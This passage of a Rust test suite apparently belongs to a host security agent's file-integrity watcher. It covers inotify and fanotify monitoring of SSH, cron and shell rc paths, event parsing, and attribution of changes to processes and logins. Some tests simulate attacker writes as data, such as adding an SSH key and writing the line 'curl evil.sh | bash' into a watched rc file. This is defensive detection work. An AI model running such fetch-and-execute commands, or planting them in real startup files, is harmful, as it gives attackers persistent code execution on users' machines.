            let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
            out.push(v["file"]["path"].as_str().unwrap_or_default().to_string());
        }
        out
    }

    /// 静默重建：旧实例停干净再起新的，已有文件不当新建补报，重建后的改动只报一次。
    /// 走 inotify：非 root 的 fanotify 能初始化却解析不了句柄，单测里收不到事件
    #[test]
    fn rebuild_replays_nothing() {
        let dir = temp_root("rebuild");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        std::fs::write(dir.join("old"), b"x").unwrap();
        std::fs::write(dir.join("sub").join("old"), b"x").unwrap();
        let targets = vec![dir.to_str().unwrap().to_string()];
        let (sink, mut rx) = test_sink();
        let start = || {
            let (fd, watched, truncated) = ino_init(&targets).unwrap();
            let (targets, sink) = (targets.clone(), sink.clone());
            Worker::spawn(move |stop| {
                ino_run(fd, watched, truncated, targets, "agent-t", &sink, stop)
            })
        };

        let first = start();
        std::fs::write(dir.join("one"), b"1").unwrap();
        let one = dir.join("one").to_str().unwrap().to_string();
        let seen = paths_within(&mut rx, 300);
        assert!(
            !seen.is_empty() && seen.iter().all(|p| *p == one),
            "{seen:?}"
        );
        let first_count = seen.len();

        drop(first);
        let second = start();
        assert!(paths_within(&mut rx, 300).is_empty(), "重建不补报已有文件");

        std::fs::write(dir.join("two"), b"2").unwrap();
        let two = dir.join("two").to_str().unwrap().to_string();
        let seen = paths_within(&mut rx, 300);
        assert!(seen.iter().all(|p| *p == two), "{seen:?}");
        // 同样一次写入，条数与重建前一样：新旧实例并存会报两遍
        assert_eq!(seen.len(), first_count, "{seen:?}");

        drop(second);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn watch_picks_up_new_subdir() {
        let dir = temp_root("dyn");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir(&dir).unwrap();
        let dir_s = dir.to_str().unwrap().to_string();

        let (fd, watched, truncated) = ino_init(std::slice::from_ref(&dir_s)).unwrap();
        let (sink, mut rx) = test_sink();
        std::thread::spawn(move || {
            ino_run(
                fd,
                watched,
                truncated,
                vec![dir_s],
                "agent-t",
                &sink,
                &Stop::default(),
            )
        });

        // 运行中新建的子目录应被动态补挂；稍等事件循环处理完再写文件
        std::fs::create_dir(dir.join("sub")).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(300));
        std::fs::write(dir.join("sub").join("evil.sh"), b"x").unwrap();

        let ev = rx.blocking_recv().expect("新建子目录里的文件事件也应上报");
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(
            v["file"]["path"],
            dir.join("sub").join("evil.sh").to_str().unwrap()
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    // 攻击者 mkdir -p ~/.ssh 紧接着写公钥：文件落地时目录还没挂上，靠补挂时补报
    #[test]
    fn backfills_files_written_before_late_root_is_watched() {
        let dir = temp_root("late-race");
        let existing = dir.join("existing");
        let late = dir.join("late");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&existing).unwrap();
        let targets = vec![
            existing.to_string_lossy().into_owned(),
            late.to_string_lossy().into_owned(),
        ];

        let (fd, watched, truncated) = ino_init(&targets).unwrap();
        let (sink, mut rx) = test_sink();
        std::thread::spawn(move || {
            ino_run(
                fd,
                watched,
                truncated,
                targets,
                "agent-t",
                &sink,
                &Stop::default(),
            )
        });

        std::fs::create_dir(&late).unwrap();
        let payload = late.join("authorized_keys");
        std::fs::write(&payload, b"ssh-ed25519 AAAA").unwrap();

        let ev = rx.blocking_recv().expect("挂上之前写进去的文件应补报");
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["file"]["path"], payload.to_str().unwrap());
        assert_eq!(v["activity_id"], 1);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn watch_picks_up_target_created_after_start() {
        let dir = temp_root("late-root");
        let existing = dir.join("existing");
        let late = dir.join("late");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&existing).unwrap();
        let targets = vec![
            existing.to_string_lossy().into_owned(),
            late.to_string_lossy().into_owned(),
        ];

        let (fd, watched, truncated) = ino_init(&targets).unwrap();
        let (sink, mut rx) = test_sink();
        std::thread::spawn(move || {
            ino_run(
                fd,
                watched,
                truncated,
                targets,
                "agent-t",
                &sink,
                &Stop::default(),
            )
        });

        std::fs::create_dir(&late).unwrap();
        std::thread::sleep(TARGET_RESCAN_INTERVAL * 3);
        let payload = late.join("job");
        std::fs::write(&payload, b"/bin/false").unwrap();

        let ev = rx.blocking_recv().expect("启动后创建的目标根应被周期补挂");
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["file"]["path"], payload.to_str().unwrap());
        assert_eq!(v["activity_id"], 1);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn missing_dirs_error() {
        assert!(ino_init(&["/nonexistent/openxdr".to_string()]).is_err());
    }

    #[test]
    fn collect_subdirs_respects_depth() {
        let dir = temp_root("depth");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("a/b/c/d/e")).unwrap();

        let root = dir.to_str().unwrap();
        let (shallow, trunc_shallow) = collect_subdirs(root, 2, MAX_TOTAL_WATCHES);
        assert_eq!(shallow.len(), 3, "限深 2 层只应收 root、a、a/b");
        assert!(!trunc_shallow);
        let (full, trunc_full) = collect_subdirs(root, 99, MAX_TOTAL_WATCHES);
        assert_eq!(full.len(), 6, "全深度应收齐 6 层目录");
        assert!(!trunc_full);
        let (missing, trunc_missing) =
            collect_subdirs("/nonexistent/openxdr", 4, MAX_TOTAL_WATCHES);
        assert!(missing.is_empty());
        assert!(!trunc_missing);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn rel_depth_matches_longest_root() {
        let roots = vec!["/etc".to_string(), "/etc/ssh".to_string()];
        assert_eq!(rel_depth(&roots, "/etc/ssh/sshd_config.d/x"), Some(2));
        assert_eq!(rel_depth(&roots, "/etc/cron.d"), Some(1));
        assert_eq!(rel_depth(&roots, "/etc/ssh"), Some(0));
        assert_eq!(rel_depth(&roots, "/var/log/x"), None);
        // /etcfoo 只是字符串前缀，不是目录前缀
        assert_eq!(rel_depth(&roots, "/etcfoo/x"), None);
    }

    #[test]
    fn watch_picks_up_newly_created_user_ssh_dir_via_parent() {
        let dir = temp_root("user-ssh");
        let _ = std::fs::remove_dir_all(&dir);
        let alice_home = dir.join("alice");
        std::fs::create_dir_all(&alice_home).unwrap();
        let ssh_dir = alice_home.join(".ssh");
        let targets = vec![ssh_dir.to_string_lossy().into_owned()];

        assert_eq!(
            ssh_parent_dirs(&targets),
            vec![alice_home.to_string_lossy().into_owned()]
        );

        let (fd, watched, truncated) = ino_init(&targets).unwrap();
        let (sink, mut rx) = test_sink();
        std::thread::spawn(move || {
            ino_run(
                fd,
                watched,
                truncated,
                targets,
                "agent-t",
                &sink,
                &Stop::default(),
            )
        });

        // 家目录下普通文件与无关子目录不应产生监控噪音
        std::fs::write(alice_home.join("notes.txt"), b"hello").unwrap();
        std::fs::create_dir(alice_home.join("work")).unwrap();
        std::fs::write(alice_home.join("work").join("main.rs"), b"fn main(){}").unwrap();
        assert!(
            paths_within(&mut rx, 60).is_empty(),
            "家目录无关文件不应上报"
        );

        // 启动时尚不存在的 ~/.ssh 新建并追加 authorized_keys，无需等待周期扫描即可补挂并捕获
        std::fs::create_dir(&ssh_dir).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(20));
        let ak = ssh_dir.join("authorized_keys");
        std::fs::write(&ak, b"ssh-ed25519 AAAA test@host\n").unwrap();

        let ev = rx
            .blocking_recv()
            .expect("新建 ~/.ssh 后写入的 authorized_keys 应立即上报");
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["file"]["path"], ak.to_str().unwrap());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn fa_parent_noise_filter_preserves_non_parent_unmatched_events() {
        let roots = vec![
            "/etc".to_string(),
            "/var/spool/cron".to_string(),
            "/home/alice/.ssh".to_string(),
            "/home/alice/.bashrc".to_string(),
        ];
        let parent_marked = HashSet::from(["/home/alice".to_string()]);

        // 家目录 parent mark 下的无关普通文件与无关子目录应被过滤
        assert!(fa_is_parent_only_noise(
            &roots,
            &parent_marked,
            "/home/alice/notes.txt"
        ));
        assert!(fa_is_parent_only_noise(
            &roots,
            &parent_marked,
            "/home/alice/work"
        ));

        // 家目录下属于监控根的 .ssh、.bashrc 及其子文件不应被过滤
        assert!(!fa_is_parent_only_noise(
            &roots,
            &parent_marked,
            "/home/alice/.ssh"
        ));
        assert!(!fa_is_parent_only_noise(
            &roots,
            &parent_marked,
            "/home/alice/.bashrc"
        ));
        assert!(!fa_is_parent_only_noise(
            &roots,
            &parent_marked,
            "/home/alice/.ssh/authorized_keys"
        ));

        // 不在 roots 字面下、但也不是 parent mark 产生的事件（如符号链接/bind mount 解析后的真实路径）必须保留上报
        assert!(!fa_is_parent_only_noise(
            &roots,
            &parent_marked,
            "/data/spool/cron/root"
        ));
        assert!(!fa_is_parent_only_noise(
            &roots,
            &parent_marked,
            "/mnt/rootfs/etc/passwd"
        ));
    }

    #[test]
    fn home_ssh_dirs_maps_users() {
        let users = vec!["alice".to_string(), "bob".to_string()];
        assert_eq!(
            home_ssh_dirs(&users),
            vec!["/home/alice/.ssh".to_string(), "/home/bob/.ssh".to_string()]
        );
    }

    #[test]
    fn rc_file_candidates_cover_root_home_and_global() {
        let users = vec!["alice".to_string()];
        let c = rc_file_candidates(&users);
        for want in [
            "/etc/profile",
            "/etc/bash.bashrc",
            "/root/.bashrc",
            "/root/.bash_profile",
            "/root/.profile",
            "/home/alice/.bashrc",
            "/home/alice/.bash_profile",
            "/home/alice/.profile",
        ] {
            assert!(c.iter().any(|p| p == want), "候选清单应含 {want}");
        }
        assert_eq!(c.len(), 8);
    }

    #[test]
    fn covered_by_dirs_respects_depth() {
        let dirs = vec!["/etc".to_string(), "/var/spool/at".to_string()];
        assert!(covered_by_dirs("/etc/profile", &dirs));
        assert!(covered_by_dirs("/etc/bash.bashrc", &dirs));
        assert!(covered_by_dirs("/var/spool/at/a0000", &dirs));
        assert!(!covered_by_dirs("/root/.bashrc", &dirs));
        assert!(!covered_by_dirs("/home/alice/.bashrc", &dirs));
        // 超过限深的嵌套文件不算被覆盖
        assert!(!covered_by_dirs("/etc/a/b/c/d/e/f", &dirs));
    }

    #[test]
    fn watch_reports_single_file_change() {
        let dir = temp_root("file");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir(&dir).unwrap();
        let file = dir.join("rc");
        std::fs::write(&file, b"x").unwrap();
        let file_s = file.to_str().unwrap().to_string();

        let (fd, watched, truncated) = ino_init(std::slice::from_ref(&file_s)).unwrap();
        let (sink, mut rx) = test_sink();
        let roots = vec![file_s.clone()];
        std::thread::spawn(move || {
            ino_run(
                fd,
                watched,
                truncated,
                roots,
                "agent-t",
                &sink,
                &Stop::default(),
            )
        });

        std::fs::write(&file, b"curl evil.sh | bash").unwrap();

        let ev = rx.blocking_recv().expect("单文件目标改动应上报");
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["file"]["path"], file_s);
        assert_eq!(v["activity_id"], 3);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn ino_activity_mapping() {
        assert_eq!(ino_activity(libc::IN_CREATE), 1);
        assert_eq!(ino_activity(libc::IN_MOVED_TO), 1);
        assert_eq!(ino_activity(libc::IN_DELETE), 4);
        assert_eq!(ino_activity(libc::IN_DELETE_SELF), 4);
        assert_eq!(ino_activity(libc::IN_MOVE_SELF), 4);
        assert_eq!(ino_activity(libc::IN_MODIFY), 3);
        assert_eq!(ino_activity(libc::IN_ATTRIB), 3);
    }

    #[test]
    fn fa_activity_mapping() {
        assert_eq!(fa_activity(libc::FAN_CREATE), 1);
        assert_eq!(fa_activity(libc::FAN_MOVED_TO), 1);
        assert_eq!(fa_activity(libc::FAN_CREATE | libc::FAN_ONDIR), 1);
        assert_eq!(fa_activity(libc::FAN_DELETE), 4);
        assert_eq!(fa_activity(libc::FAN_MOVED_FROM), 4);
        assert_eq!(fa_activity(libc::FAN_DELETE_SELF), 4);
        assert_eq!(fa_activity(libc::FAN_MOVE_SELF), 4);
        assert_eq!(fa_activity(libc::FAN_MODIFY), 3);
        assert_eq!(fa_activity(libc::FAN_ATTRIB), 3);
    }

    /// 按 fanotify_event_metadata + FID 信息记录的真实布局构造一条语料。
    fn build_fid_event_typed(
        info_type: u8,
        mask: u64,
        pid: i32,
        fsid: (i32, i32),
        handle: &[u8],
        name: &str,
    ) -> Vec<u8> {
        let name_z = format!("{name}\0");
        let info_len = 4 + 8 + 4 + 4 + handle.len() + name_z.len();
        let event_len = 24 + info_len;
        let mut b = Vec::new();
        b.extend_from_slice(&(event_len as u32).to_ne_bytes());
        b.push(libc::FANOTIFY_METADATA_VERSION);
        b.push(0); // reserved
        b.extend_from_slice(&24u16.to_ne_bytes()); // metadata_len
        b.extend_from_slice(&mask.to_ne_bytes());
        b.extend_from_slice(&(-1i32).to_ne_bytes()); // fd = FAN_NOFD
        b.extend_from_slice(&pid.to_ne_bytes());
        b.push(info_type);
        b.push(0); // pad
        b.extend_from_slice(&(info_len as u16).to_ne_bytes());
        b.extend_from_slice(&fsid.0.to_ne_bytes());
        b.extend_from_slice(&fsid.1.to_ne_bytes());
        b.extend_from_slice(&(handle.len() as u32).to_ne_bytes());
        b.extend_from_slice(&1i32.to_ne_bytes()); // handle_type
        b.extend_from_slice(handle);
        b.extend_from_slice(name_z.as_bytes());
        b
    }

    fn build_fid_event(
        mask: u64,
        pid: i32,
        fsid: (i32, i32),
        handle: &[u8],
        name: &str,
    ) -> Vec<u8> {
        build_fid_event_typed(libc::FAN_EVENT_INFO_TYPE_FID, mask, pid, fsid, handle, name)
    }

    #[test]
    fn fa_parse_accepts_dfid_and_dfid_name() {
        // 涉名事件（建/删/移动）内核发 DFID_NAME：句柄是父目录的，name 是目录项名
        for t in [2u8, 3u8] {
            let buf = build_fid_event_typed(t, libc::FAN_CREATE, 7, (8, 1), &[1, 2], "x.sh");
            let events = fa_parse(&buf);
            assert_eq!(events.len(), 1, "info_type={t} 应解析出事件");
            let fid = events[0].fid.as_ref().expect("DFID 家族应解析出句柄记录");
            assert_eq!(fid.name, "x.sh");
        }
    }

    #[test]
    fn fa_parse_extracts_fid_and_name() {
        let buf = build_fid_event(
            libc::FAN_CREATE,
            4242,
            (8, 1),
            &[0xde, 0xad, 0xbe, 0xef],
            "evil.sh",
        );
        let events = fa_parse(&buf);
        assert_eq!(events.len(), 1);
        let ev = &events[0];
        assert_eq!(ev.mask, libc::FAN_CREATE);
        assert_eq!(ev.pid, 4242);
        let fid = ev.fid.as_ref().expect("应解析出 FID 记录");
        assert_eq!(fid.fsid, (8, 1));
        assert_eq!(fid.name, "evil.sh");
        // fh 从 handle_bytes 字段起：句柄长度(4) + handle_type(4) + 句柄本体，
        // 整体即 struct file_handle，直接交给 open_by_handle_at
        assert_eq!(u32::from_ne_bytes(fid.fh[..4].try_into().unwrap()), 4);
        assert_eq!(i32::from_ne_bytes(fid.fh[4..8].try_into().unwrap()), 1);
        assert_eq!(&fid.fh[8..], &[0xde, 0xad, 0xbe, 0xef]);
    }

    #[test]
    fn fa_parse_handles_no_name_and_truncation() {
        // 无名事件（如 FAN_MODIFY 落在文件本体上）：name 为空
        let buf = build_fid_event(libc::FAN_MODIFY, 1, (0, 0), &[1, 2], "");
        let events = fa_parse(&buf);
        assert_eq!(events[0].fid.as_ref().unwrap().name, "");

        // 缓冲在事件中间截断：整条丢弃，不能产出半个事件
        let buf = build_fid_event(libc::FAN_DELETE, 1, (0, 0), &[1, 2], "x");
        assert!(fa_parse(&buf[..buf.len() - 3]).is_empty());

        // 版本号不符：解析失步，丢弃
        let mut bad = build_fid_event(libc::FAN_DELETE, 1, (0, 0), &[1, 2], "x");
        bad[4] = 99;
        assert!(fa_parse(&bad).is_empty());
    }

    #[test]
    fn file_event_proc_fills_process_context() {
        // 用当前测试进程自己的 pid：/proc 一定可读，属主一定能解析
        let pid = std::process::id();
        let (_, ev) = file_event_proc("agent-t", "/etc/ssh/sshd_config", 3, pid);
        assert_eq!(ev.class_uid, CLASS_FILE_ACTIVITY);
        assert!(!ev.username.is_empty(), "当前进程属主应可解析");
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["activity_id"], 3);
        assert_eq!(v["file"]["path"], "/etc/ssh/sshd_config");
        assert_eq!(v["process"]["pid"], pid);
        assert!(!v["process"]["name"].as_str().unwrap().is_empty());
        assert!(!v["process"]["file"]["path"].as_str().unwrap().is_empty());
    }

    /// 登录后一条命令直接写 authorized_keys：写入落在日志到达之前，等到日志仍要带上归属
    #[test]
    fn file_event_waits_for_the_login_of_a_new_session() {
        use super::super::sshsession::{Proc, Tracker, parse_accepted};
        let t = Tracker::new(|pid| {
            Some(Proc {
                session: pid,
                start: 1,
            })
        });
        let ev = std::thread::scope(|s| {
            s.spawn(|| {
                std::thread::sleep(std::time::Duration::from_millis(100));
                let msg = "Accepted publickey for root from 10.0.0.9 port 5 ssh2";
                t.accepted(7, parse_accepted(msg).unwrap(), u64::MAX);
            });
            let path = "/root/.ssh/authorized_keys";
            file_event_with("agent-t", path, 3, std::process::id(), |_| {
                Some(t.wait(7, Instant::now(), || Some(true)))
            })
            .1
        });
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["login_session"]["src_ip"], "10.0.0.9");
        assert_eq!(v["file"]["path"], "/root/.ssh/authorized_keys");
    }

    /// 等日志期间写入者退场、pid 换了主人：事件仍挂在写入那一刻的进程上，时间也取写入那一刻
    #[test]
    fn file_event_keeps_the_writer_that_exits_while_waiting() {
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let pid = child.id();
        let ppid = u32::MAX - 8;
        let _guard = super::super::registry::LIVE_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let live = std::sync::Arc::new(std::sync::Mutex::new(
            super::super::ProcessRegistry::default(),
        ));
        super::super::registry::publish(&live);
        let (parent_guid, guid) = {
            let mut reg = live.lock().unwrap();
            let (pg, _) = reg.register(ppid, None);
            let (g, _) = reg.register(pid, Some(ppid));
            reg.set_cmd_line(pid, Some("sleep 30"));
            reg.annotate(pid, None, None, Some("01a1-cmd".into()));
            (pg, g)
        };
        let mut waiting_from = None;
        let path = "/root/.ssh/authorized_keys";
        let (_, ev) = file_event_with("agent-t", path, 3, pid, |pid| {
            waiting_from = Some(SystemTime::now());
            child.kill().unwrap();
            child.wait().unwrap();
            let mut reg = live.lock().unwrap();
            reg.forget(pid);
            reg.register(pid, None);
            reg.set_cmd_line(pid, Some("someone else"));
            Some(Some(std::sync::Arc::new(serde_json::json!({ "uid": "7" }))))
        });
        super::super::registry::clear();

        assert_eq!(ev.process_guid, guid.to_string());
        assert_eq!(ev.parent_process_guid, parent_guid.to_string());
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["process"]["cmd_line"], "sleep 30");
        assert_eq!(v["platform_command"]["uid"], "01a1-cmd");
        assert_eq!(v["login_session"]["uid"], "7");
        let waiting_from = waiting_from.unwrap().duration_since(UNIX_EPOCH).unwrap();
        assert!(ev.ts_unix_ns <= waiting_from.as_nanos() as i64);
    }

    #[test]
    fn file_event_proc_takes_registered_identity() {
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let pid = child.id();
        // 父进程用一个不会是真实 pid 的号：只在注册表里出现
        let ppid = u32::MAX - 7;
        let _guard = super::super::registry::LIVE_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let live = std::sync::Arc::new(std::sync::Mutex::new(
            super::super::ProcessRegistry::default(),
        ));
        super::super::registry::publish(&live);
        let (parent_guid, guid) = {
            let mut reg = live.lock().unwrap();
            let (pg, _) = reg.register(ppid, None);
            reg.describe(ppid, "sh", Some("/bin/sh"));
            reg.set_cmd_line(ppid, Some("sh -c openxdr-cmd"));
            let (g, _) = reg.register(pid, Some(ppid));
            reg.describe(pid, "sleep", Some("/usr/bin/sleep"));
            reg.set_cmd_line(pid, Some("sleep 30"));
            reg.annotate(pid, None, None, Some("01a1-cmd".into()));
            for (process, guid) in [(ppid, pg), (pid, g)] {
                reg.hold(
                    process,
                    AgentEvent {
                        process_guid: guid.to_string(),
                        ..Default::default()
                    },
                );
            }
            (pg, g)
        };
        let (launches, ev) = file_event_proc("agent-t", "/etc/systemd/system/x.timer", 1, pid);
        assert!(
            live.lock().unwrap().take_outbox().is_empty(),
            "被折叠的启动事件应当场带出，不再滞留在 outbox"
        );
        let _ = child.kill();
        let _ = child.wait();
        // 进程已退出：创建时间读不到，不再拿注册表里的登记顶替
        let (_, gone) = file_event_proc("agent-t", "/etc/systemd/system/x.timer", 1, pid);
        super::super::registry::clear();

        assert_eq!(ev.process_guid, guid.to_string());
        assert_eq!(ev.parent_process_guid, parent_guid.to_string());
        let released: Vec<_> = launches.iter().map(|e| e.process_guid.as_str()).collect();
        assert_eq!(
            released,
            [ev.parent_process_guid.as_str(), ev.process_guid.as_str()],
            "文件事件引用的启动事件应按父子顺序补发"
        );
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["process"]["uid"], guid.to_string());
        assert_eq!(v["process"]["cmd_line"], "sleep 30");
        assert_eq!(
            v["process"]["parent_process"]["uid"],
            parent_guid.to_string()
        );
        assert_eq!(v["process"]["parent_process"]["file"]["path"], "/bin/sh");
        assert_eq!(
            v["process"]["parent_process"]["cmd_line"],
            "sh -c openxdr-cmd"
        );
        assert_eq!(v["platform_command"]["uid"], "01a1-cmd");

        assert!(gone.process_guid.is_empty() && gone.parent_process_guid.is_empty());
        let v: serde_json::Value = serde_json::from_str(&gone.raw_json).unwrap();
        assert!(v["process"].get("uid").is_none() && v.get("platform_command").is_none());
    }

    #[test]
    fn collect_subdirs_skips_symlinks_and_enforces_limit() {
        let base =
            std::env::temp_dir().join(format!("openxdr-fswatch-subdirs-{}", uuid::Uuid::new_v4()));
        let root = base.join("root");
        let outside = base.join("outside");
        let outside_child = outside.join("secret");
        std::fs::create_dir_all(root.join("real/sub")).unwrap();
        std::fs::create_dir_all(&outside_child).unwrap();
        // 指向外部目录的符号链接与指向自身的循环符号链接
        std::os::unix::fs::symlink(&outside, root.join("link_out")).unwrap();
        std::os::unix::fs::symlink(&root, root.join("link_loop")).unwrap();

        let (found, truncated_normal) =
            collect_subdirs(&root.to_string_lossy(), 4, MAX_TOTAL_WATCHES);
        assert!(!truncated_normal);
        assert!(
            found.iter().any(|p| p.ends_with("/real/sub")),
            "真实子目录应被收集：{found:?}"
        );
        assert!(
            !found
                .iter()
                .any(|p| p.contains("link_out") || p.contains("link_loop")),
            "符号链接目录不得被遍历：{found:?}"
        );

        // 根目录本身若是软链，也必须直接拦截（open O_NOFOLLOW）
        let link_root = base.join("root_symlink");
        std::os::unix::fs::symlink(&root, &link_root).unwrap();
        let (from_link, _) = collect_subdirs(&link_root.to_string_lossy(), 4, MAX_TOTAL_WATCHES);
        assert!(from_link.is_empty(), "软链根目录不得被收集：{from_link:?}");

        // 构造多个兄弟子目录，验证超过上限时会被截断并明确返回 truncated = true
        for i in 0..10 {
            std::fs::create_dir_all(root.join(format!("d{i}"))).unwrap();
        }
        let (limited, truncated) = collect_subdirs(&root.to_string_lossy(), 4, 5);
        assert_eq!(limited.len(), 5, "目录总数不得超过上限：{limited:?}");
        assert!(truncated, "超预算时必须返回 truncated = true");

        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn ino_global_budget_truncates_and_reconcile_recovers_when_budget_frees() {
        let base =
            std::env::temp_dir().join(format!("openxdr-fswatch-budget-{}", uuid::Uuid::new_v4()));
        let root_a = base.join("a");
        let root_b = base.join("b");
        for i in 0..3 {
            std::fs::create_dir_all(root_a.join(format!("sa{i}"))).unwrap();
            std::fs::create_dir_all(root_b.join(format!("sb{i}"))).unwrap();
        }
        let targets = vec![
            root_a.to_string_lossy().into_owned(),
            root_b.to_string_lossy().into_owned(),
        ];

        // 两个根总计 8 个目录（各 4 个），全局总预算设为 6：
        // root_a 拿 4 个，root_b 只能拿到剩余 2 个并记入 truncated_roots
        let (fd, mut watched, mut truncated_roots) = ino_init_with_budget(&targets, 6).unwrap();
        assert_eq!(watched.len(), 6, "全局 watch 总数不得超过总预算 6");
        assert!(
            truncated_roots.contains(&targets[1]),
            "被截断的根应登记到 truncated_roots：{truncated_roots:?}"
        );

        // 模拟腾出余量（预算放宽到 10，或旧 watch 释放）后，reconcile 必须对截断过的根补挂剩余目录
        let fresh = ino_reconcile(fd, &targets, &mut watched, &mut truncated_roots, 10);
        assert_eq!(fresh.len(), 2, "应补挂之前漏掉的 2 个子目录：{fresh:?}");
        assert_eq!(watched.len(), 8);
        assert!(
            truncated_roots.is_empty(),
            "补挂完整后应清除 truncated_roots：{truncated_roots:?}"
        );

        // SAFETY: 测试独占 fd，结束前关闭
        unsafe { libc::close(fd) };
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn wide_directory_bounds_stack_memory_by_remaining_budget() {
        let base =
            std::env::temp_dir().join(format!("openxdr-fswatch-wide-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&base).unwrap();
        // 在单层宽目录下创建 200 个兄弟子目录，但预算只给 12
        for i in 0..200 {
            std::fs::create_dir(base.join(format!("child_{i:03}"))).unwrap();
        }

        let (found, truncated, peak_stack) =
            collect_subdirs_tracked(&base.to_string_lossy(), MAX_DEPTH, 12, |_| false);
        assert!(truncated, "宽目录超预算必须标记 truncated = true");
        assert_eq!(found.len(), 12, "返回目录数不得超过剩余预算 12");
        assert!(
            peak_stack <= 12,
            "宽目录遍历栈峰值 {peak_stack} 不得超过剩余预算 12，防止把海量孩子压进 stack"
        );

        let _ = std::fs::remove_dir_all(&base);
    }

    /// 无权按句柄还原路径时（非 root、非特权容器）当场拒绝 fanotify，不等自检静默再切换
    #[test]
    fn fanotify_is_rejected_without_handle_permission() {
        let dir = temp_root("handle");
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.to_str().unwrap().to_string();
        let Some((fsid, fh)) = path_handle(&path) else {
            return; // 这个文件系统不支持句柄
        };
        let mut mounts = HashMap::new();
        let resolved = fa_resolve(
            &mut mounts,
            &Fid {
                fsid,
                fh: &fh,
                name: "",
            },
        );
        let denied = matches!(&resolved, Err(e) if e.raw_os_error() == Some(libc::EPERM));
        match fa_setup(std::slice::from_ref(&path)) {
            Ok((st, _)) => {
                assert!(!denied, "没权限还原路径，不该用 fanotify");
                fa_close(st);
            }
            Err(e) if denied => assert_eq!(e.raw_os_error(), Some(libc::EPERM)),
            Err(_) => {} // 这台机器的 fanotify 本来就用不了
        }
        if let Ok(p) = resolved {
            assert_eq!(p, path);
        }
        for fd in mounts.into_values() {
            // SAFETY: mounts 独占这些挂载点 fd，测试结束时逐一关闭。
            unsafe { libc::close(fd) };
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// rm -rf 子目录再原地 mkdir：ext4 常复用同一 inode 号，新目录也必须重新打标，
    /// 里面的写入照常上报。需要 root（非 root 拿不到 fanotify 句柄解析权限，直接跳过）
    #[test]
    fn fanotify_remarks_dir_recreated_in_place() {
        let dir = temp_root("fa-recreate");
        let sub = dir.join("sub");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(sub.join("deep")).unwrap();
        let Ok((st, _)) = fa_setup(&[dir.to_string_lossy().into_owned()]) else {
            let _ = std::fs::remove_dir_all(&dir);
            return;
        };
        let (sink, mut rx) = test_sink();
        let worker = Worker::spawn(move |stop| fa_run(st, "agent-t", &sink, stop));

        std::fs::remove_dir_all(&sub).unwrap();
        std::fs::create_dir_all(sub.join("deep")).unwrap();
        paths_within(&mut rx, 300);

        let shallow = sub.join("evil");
        let deep = sub.join("deep").join("evil");
        std::fs::write(&shallow, b"x").unwrap();
        std::fs::write(&deep, b"x").unwrap();
        let seen = paths_within(&mut rx, 300);
        for p in [&shallow, &deep] {
            assert!(
                seen.iter().any(|s| s == p.to_str().unwrap()),
                "{p:?} 未上报：{seen:?}"
            );
        }

        drop(worker);
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// 单文件目标删后原地重建（可能复用同一 inode 号）：周期补扫重打 mark，之后的修改照常上报。需要 root
    #[test]
    fn fanotify_remarks_file_recreated_in_place() {
        let dir = temp_root("fa-recreate-file");
        let rc = dir.join("bashrc");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(&rc, b"a").unwrap();
        let Ok((st, _)) = fa_setup(&[rc.to_string_lossy().into_owned()]) else {
            let _ = std::fs::remove_dir_all(&dir);
            return;
        };
        let (sink, mut rx) = test_sink();
        let worker = Worker::spawn(move |stop| fa_run(st, "agent-t", &sink, stop));

        std::fs::remove_file(&rc).unwrap();
        std::fs::write(&rc, b"b").unwrap();
        // 等补扫：poll 超时 1 秒后必然跑一轮
        paths_within(&mut rx, 1500);

        std::fs::write(&rc, b"c").unwrap();
        let seen = paths_within(&mut rx, 300);
        assert!(seen.iter().any(|s| s == rc.to_str().unwrap()), "{seen:?}");

        drop(worker);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn silent_fanotify_rebuilds_fall_back_to_inotify() {
        // 第 1 次静默重建仍允许再试一次 fanotify（容忍瞬时故障）
        assert!(should_prefer_fanotify_on_rebuild(Backend::Fanotify, 0));
